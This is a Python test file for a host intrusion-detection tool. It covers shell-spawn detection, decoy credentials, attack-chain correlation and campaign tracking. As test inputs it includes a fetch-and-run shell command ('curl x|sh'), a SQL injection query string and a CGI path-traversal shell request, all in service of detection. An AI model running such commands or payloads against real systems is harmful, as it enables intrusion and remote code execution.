"""Runtime monitor, deception, attack-chain correlation, campaigns."""
import os
import struct
import time

import pytest

from port_authority.bus import EventBus
from port_authority.config import CampaignConfig, Config, CorrelationConfig, DeceptionConfig, RuntimeConfig
from port_authority.correlate import CampaignTracker, Correlator, payload_shape, severity_of, stage_of
from port_authority.deception import Deception, decoy_file_content, generate_tokens
from port_authority.engine.pipeline import Pipeline
from port_authority.lists import ListManager
from port_authority.sensors.runtime import ProcInfo, RuntimeMonitor, parse_events
from port_authority.store import EventStore

from .conftest import http


# ---------------------------------------------------------------- runtime
def proc(pid, comm, exe, uid=33, ppid=1, cmd=""):
    return ProcInfo(pid=pid, ppid=ppid, uid=uid, comm=comm, exe=exe, cmdline=cmd or exe)


@pytest.fixture
def monitor():
    return RuntimeMonitor(RuntimeConfig(enabled=True), lambda *a: None)


def test_service_spawning_shell_is_post_exploitation(monitor):
    score, reason = monitor.classify(proc(20, "sh", "/usr/bin/dash", cmd="sh -c curl x|sh"), proc(10, "nginx", "/usr/sbin/nginx"))
    assert score == 95 and "post-exploitation" in reason and "nginx[10]" in reason
    # a service user counts even if the process name is unusual
    # (whether uid 33 is a service user depends on the host's /etc/passwd: www-data on Debian, nobody-ish elsewhere)
    found = monitor.classify(proc(21, "bash", "/usr/bin/bash"), proc(11, "my-app", "/opt/app", uid=33))
    assert found is None or found[0] == 95


def test_allowed_pairs_and_benign_children(monitor):
    assert monitor.classify(proc(20, "sendmail", "/usr/sbin/sendmail"), proc(10, "php-fpm8.2", "/usr/sbin/php-fpm8.2")) is None
    assert monitor.classify(proc(20, "convert", "/usr/bin/convert"), proc(10, "php-fpm8.2", "/usr/sbin/php-fpm8.2")) is None
    assert monitor.classify(proc(20, "bash", "/usr/bin/bash", uid=1000), proc(10, "sshd", "/usr/sbin/sshd", uid=0)) is None


def test_temp_and_memfd_execs(monitor):
    assert monitor.classify(proc(30, "x", "/tmp/.x/kworker", uid=1000), proc(1, "cron", "/usr/sbin/cron", uid=0))[0] == 80
    assert monitor.classify(proc(31, "x", "/memfd:payload (deleted)", uid=1000), None)[0] == 90


def test_parse_proc_connector_messages():
    def msg(what, payload):
        ev = struct.pack("=IIQ", what, 0, 123) + payload
        cn = struct.pack("=IIIIHH", 1, 1, 0, 0, len(ev), 0) + ev
        nl = struct.pack("=IHHII", 16 + len(cn), 3, 0, 0, 0) + cn
        return nl + b"\0" * ((4 - len(nl) % 4) % 4)
    data = (msg(1, struct.pack("=IIII", 10, 10, 20, 20)) + msg(2, struct.pack("=II", 20, 20))
            + msg(0x80000000, struct.pack("=IIII", 20, 20, 0, 0)))
    assert list(parse_events(data)) == [("fork", (10, 10, 20, 20)), ("exec", (20, 20)), ("exit", (20, 20))]


@pytest.mark.skipif(os.geteuid() != 0, reason="process-events connector needs CAP_NET_ADMIN")
def test_runtime_monitor_live(tmp_path):
    import shutil
    import subprocess
    hits = []
    mon = RuntimeMonitor(RuntimeConfig(enabled=True, service_processes=["pa-fake-svc"], temp_exec_score=0),
                         lambda c, p, s, r: hits.append(r))
    mon.start()
    if mon.error:
        pytest.skip(mon.error)
    fake = tmp_path / "pa-fake-svc"
    shutil.copy("/bin/sh", fake)
    subprocess.run([str(fake), "-c", "curl --version >/dev/null 2>&1; true"])
    deadline = time.time() + 3
    while not hits and time.time() < deadline:
        time.sleep(0.05)
    mon.stop()
    assert hits and "pa-fake-svc" in hits[0]


# ---------------------------------------------------------------- deception
def test_deception_scoring_and_plant(tmp_path):
    d = Deception(DeceptionConfig(enabled=True, decoy_paths=["/admin-portal-old/"]), str(tmp_path))
    from port_authority.engine.normalize import normalize
    assert d.score(normalize(http("/admin-portal-old/index.php")), "", 443)[0] == 95
    assert d.score(normalize(http("/admin-portal/")), "", 443) == (0, [])
    path = d.plant(str(tmp_path / "creds.bak"))
    tok = d.tokens[-1]
    assert oct(os.stat(path).st_mode & 0o777) == "0o600" and tok["password"] in open(path).read()
    with pytest.raises(ValueError, match="refusing to overwrite"):
        d.plant(path)
    body = f"POST /login HTTP/1.1\n\nuser=x&pass={tok['password']}"
    assert d.score(normalize(body), body, 443)[0] == 98
    assert d.is_canary_user(tok["username"]) and not d.is_canary_user("root")
    # tokens persist (root-only file)
    assert Deception(DeceptionConfig(), str(tmp_path)).is_canary_user(tok["username"])


def test_generated_tokens_look_real():
    t = generate_tokens()
    assert t["username"].startswith("svc_backup_") and t["api_key"].startswith("pak_live_")
    assert t["password"] in decoy_file_content(t)


def test_canary_username_in_ssh_log_bans(tmp_path):
    from port_authority.config import AuthlogConfig
    from port_authority.sensors.authlog import AuthlogSensor
    cfg = Config()
    cfg.engine.custom_rules_dir = ""
    cfg.general.mode = "enforce"
    lists = ListManager()
    pipeline = Pipeline.build(cfg, lists, store=EventStore(":memory:"))
    d = Deception(DeceptionConfig(enabled=True), str(tmp_path))
    user = d.generate()["username"]
    sensor = AuthlogSensor(AuthlogConfig(source="file", max_failures=10), pipeline, deception=d)
    sensor.handle_line(f"sshd[1]: Failed password for {user} from 203.0.113.99 port 4 ssh2", now=1000.0)
    assert lists.is_banned("203.0.113.99")


# ---------------------------------------------------------------- correlation
def ev(id_, ip, score, reasons, sensor="nfqueue", ts=1000.0, direction="in", port=443, process=None):
    return {"id": id_, "ts": ts, "src_ip": ip, "score": score, "reasons": reasons, "sensor": sensor,
            "direction": direction, "dst_port": port, "proto": "tcp", "process": process}


def test_stage_mapping():
    assert stage_of(ev(1, "x", 95, ["honeypot: connection to telnet port 23"], sensor="honeypot")) == "recon"
    assert stage_of(ev(1, "x", 98, ["rule PA-5001 Log4Shell JNDI lookup (98)"])) == "exploit"
    assert stage_of(ev(1, "x", 65, ["rule PA-8001 Sensitive file probe (65)"])) == "recon"
    assert stage_of(ev(1, "x", 92, ["sshd brute force: 6 failed logins"], sensor="authlog")) == "credential"
    assert stage_of(ev(1, "local", 95, ["post-exploitation: ..."], sensor="runtime", direction="local")) == "post_exploit"
    assert severity_of(["recon", "exploit", "post_exploit"]) == "critical" and severity_of(["recon"]) == "low"


def test_chain_links_post_exploitation_to_attacker_and_bans():
    bus = EventBus()
    alerts = []
    bus.subscribe("alert", lambda t, p: alerts.append(p))
    store = EventStore(":memory:")
    lists = ListManager()
    c = Correlator(CorrelationConfig(), store, lists, bus, mode_getter=lambda: "enforce")
    c.on_event(ev(1, "203.0.113.5", 95, ["honeypot: telnet"], sensor="honeypot", ts=900))
    c.on_event(ev(2, "203.0.113.5", 98, ["rule PA-5001 Log4Shell JNDI lookup (98)"], ts=1000))
    inc = c.on_event(ev(3, "local", 95, ["post-exploitation: service java[9] started /usr/bin/curl"], sensor="runtime",
                        direction="local", ts=1030, process="curl[77]"))
    assert inc["key"] == "203.0.113.5" and inc["severity"] == "critical"
    assert inc["stages"] == ["recon", "exploit", "post_exploit"]
    assert lists.is_banned("203.0.113.5") and lists.bans()[0].added_by == "correlator"
    assert [a["title"].split()[0] for a in alerts if a["kind"] == "incident"] == ["HIGH", "CRITICAL"]
    assert store.list_incidents(min_severity="critical")[0]["key"] == "203.0.113.5"


def test_post_exploit_outside_window_is_not_linked():
    c = Correlator(CorrelationConfig(post_exploit_window="60s"), None, ListManager())
    c.on_event(ev(2, "203.0.113.6", 98, ["rule PA-5001 Log4Shell JNDI lookup (98)"], ts=1000))
    inc = c.on_event(ev(3, "local", 95, ["post-exploitation"], sensor="runtime", direction="local", ts=2000,
                        process="sh[1]"))
    assert inc["key"].startswith("host:")


# ---------------------------------------------------------------- campaigns
def test_payload_shape_masks_variables():
    a = payload_shape("GET /index.php?id=1%27%20UNION%20SELECT%2042,deadbeefcafe HTTP/1.1\nuser-agent: x")
    b = payload_shape("GET /index.php?id=7%27%20UNION%20SELECT%2099,0123456789ab HTTP/1.1\nuser-agent: y")
    assert a == b and payload_shape("GET / HTTP") is None


def test_campaign_detection_and_blocking(tmp_path):
    bus = EventBus()
    alerts = []
    bus.subscribe("alert", lambda t, p: alerts.append(p))
    tracker = CampaignTracker(CampaignConfig(min_sources=3), str(tmp_path), bus)
    payload = "GET /cgi-bin/.%2e/.%2e/bin/sh?cmd={n} HTTP/1.1"
    for i in range(3):
        tracker.on_event({"src_ip": f"198.51.100.{i}", "score": 70, "direction": "in", "ts": time.time() + i,
                          "excerpt": payload.format(n=i)})
    assert alerts and alerts[0]["kind"] == "campaign" and len(tracker.list()) == 1
    cfg = Config()
    cfg.engine.custom_rules_dir = ""
    pipeline = Pipeline.build(cfg, ListManager())
    pipeline.scorers.append(tracker.score)
    res = pipeline.analyze_content(text=payload.format(n=999))
    assert res.score >= 92 and any("campaign C-1" in r for r in res.reasons)
    assert CampaignTracker(CampaignConfig(min_sources=3), str(tmp_path)).list()[0]["id"] == "C-1"  # persisted


def test_runtime_detection_is_on_by_default():
    assert RuntimeConfig().enabled is True


def _chain(m, *procs):
    for p in procs:
        m._remember(p)


@pytest.mark.parametrize("launcher", ["cron", "crond", "su", "sudo", "sshd"])
def test_service_user_shell_from_cron_or_an_admin_session_is_not_an_exploit(launcher):
    # www-data's crontab running `wget -q -O - https://site/wp-cron.php`, or `sudo -u www-data sh`
    m = RuntimeMonitor(RuntimeConfig(), lambda *a: None)
    m._service_uids = {33}
    _chain(m, proc(5, launcher, f"/usr/sbin/{launcher.lower()}", uid=0, ppid=1),
           proc(6, "sh", "/usr/bin/dash", uid=33, ppid=5))
    assert m.classify(proc(7, "wget", "/usr/bin/wget", uid=33, ppid=6), m._cache[6]) is None


def test_service_user_shell_from_an_app_or_a_service_is_still_reported():
    m = RuntimeMonitor(RuntimeConfig(), lambda *a: None)
    m._service_uids = {33}
    # an app running as www-data under a launcher nobody listed (fcgiwrap)
    _chain(m, proc(5, "fcgiwrap", "/usr/sbin/fcgiwrap", uid=33, ppid=1), proc(6, "sh", "/usr/bin/dash", uid=33, ppid=5))
    assert m.classify(proc(7, "curl", "/usr/bin/curl", uid=33, ppid=6), m._cache[6])[0] == 95
    # a web shell that goes through sudo: php-fpm is on the way, so the launcher does not excuse it
    _chain(m, proc(15, "php-fpm8.2", "/usr/sbin/php-fpm8.2", uid=33, ppid=1),
           proc(16, "sudo", "/usr/bin/sudo", uid=0, ppid=15), proc(17, "sh", "/usr/bin/dash", uid=33, ppid=16))
    assert m.classify(proc(18, "curl", "/usr/bin/curl", uid=33, ppid=17), m._cache[17])[0] == 95
    # and a shell straight under nginx is reported whatever started nginx
    _chain(m, proc(25, "sudo", "/usr/bin/sudo", uid=0, ppid=1), proc(26, "nginx", "/usr/sbin/nginx", uid=33, ppid=25))
    assert m.classify(proc(27, "sh", "/usr/bin/dash", uid=33, ppid=26), m._cache[26])[0] == 95
